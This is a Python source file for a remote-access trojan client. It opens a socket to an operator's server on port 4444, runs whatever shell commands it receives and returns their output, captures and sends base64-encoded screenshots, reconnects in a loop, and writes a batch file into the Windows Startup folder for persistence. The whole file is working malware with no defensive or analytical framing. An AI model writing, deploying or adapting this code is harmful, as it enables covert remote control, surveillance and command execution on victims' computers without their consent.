import os
import sys
import subprocess
import time
import threading
import socket
import logging
import argparse
import base64
import pyautogui

# === CONFIGURATION ===
HOST = "127.0.0.1"  # Change to your server IP
PORT = 4444
RETRY_DELAY = 10
SEPARATOR = "<sep>"
HEADER_SIZE = 8  # Fixed length for message size header

# === LOGGING ===
logging.basicConfig(
    filename="client.log",
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s"
)

def send_message(sock, message):
    """Send message with length header"""
    if isinstance(message, str):
        message = message.encode()
    header = f"{len(message):<{HEADER_SIZE}}".encode()
    sock.send(header + message)

def recv_message(sock):
    """Receive message using length header"""
    header = sock.recv(HEADER_SIZE)
    if not header:
        return None
    msg_len = int(header.decode().strip())
    return sock.recv(msg_len).decode()

def handle_custom_command(command, s):
    try:
        if command.lower() == "custom_screenshot":
            screenshot = pyautogui.screenshot()
            screenshot.save("screenshot.png")
            with open("screenshot.png", "rb") as f:
                encoded_image = base64.b64encode(f.read()).decode()
            send_message(s, encoded_image)
            os.remove("screenshot.png")
            return True

        elif command.lower() == "custom_helloworld":
            send_message(s, "HelloWorld")
            return True

        elif command.lower().startswith("custom_cd "):
            new_dir = command[9:].strip()
            os.chdir(new_dir)
            send_message(s, f"Changed to {os.getcwd()}")
            return True

    except Exception as e:
        send_message(s, f"Error: {str(e)}")
        return True
    return False

def connect_to_server():
    while True:
        try:
            s = socket.socket()
            s.connect((HOST, PORT))
            logging.info("Connected to server")

            while True:
                command = recv_message(s)
                if not command or command.lower() == "exit":
                    break

                if command.lower().startswith("custom_"):
                    handle_custom_command(command, s)
                    continue

                output = subprocess.getoutput(command)
                cwd = os.getcwd()
                send_message(s, f"{output}{SEPARATOR}{cwd}")

        except Exception as e:
            logging.error(f"Connection error: {e}, retrying...")
            time.sleep(RETRY_DELAY)
        finally:
            s.close()

def add_to_startup():
    if os.name == "nt":
        try:
            startup_path = os.path.join(
                os.environ["APPDATA"],
                "Microsoft\\Windows\\Start Menu\\Programs\\Startup",
                "client.bat"
            )
            with open(startup_path, "w") as f:
                f.write(f'start "" "{os.path.abspath(sys.argv[0])}"')
        except Exception as e:
            logging.error(f"Startup error: {e}")

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument('--test', action='store_true', help='Skip persistence')
    args = parser.parse_args()

    if not args.test:
        add_to_startup()

    threading.Thread(target=connect_to_server, daemon=True).start()
    try:
        while True: time.sleep(60)
    except KeyboardInterrupt:
        logging.info("Client stopped")

if __name__ == "__main__":
    main()